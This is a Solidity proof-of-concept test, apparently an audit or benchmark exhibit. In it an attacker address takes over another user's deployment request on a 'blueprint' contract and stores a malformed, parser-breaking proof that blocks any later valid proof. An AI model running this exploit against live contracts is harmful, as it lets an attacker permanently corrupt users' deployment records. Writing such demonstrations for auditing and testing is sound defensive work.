// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_196_L10_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        address attacker = address(0xA11CE);
        address user = address(0xB0B);
        _attacker(attacker);
        _victim(user);
        _protocol(address(blueprint));

        bytes32 pid = keccak256("parser-breaking-proof-project");
        vm.prank(user);
        bytes32 reqId = blueprint.createProjectIDAndDeploymentRequest(pid, "proposal", "url");

        vm.prank(attacker);
        blueprint.submitDeploymentRequest(pid, reqId);

        string memory garbage = "not-base64!!!{{\"json\":true}}\x00\xff";
        vm.prank(attacker);
        blueprint.submitProofOfDeployment(pid, reqId, garbage);

        assertEq(blueprint.getDeploymentProof(reqId), garbage, "garbage proof not stored");

        vm.prank(attacker);
        vm.expectRevert("Already submitted proof");
        blueprint.submitProofOfDeployment(pid, reqId, "another");
    }
}
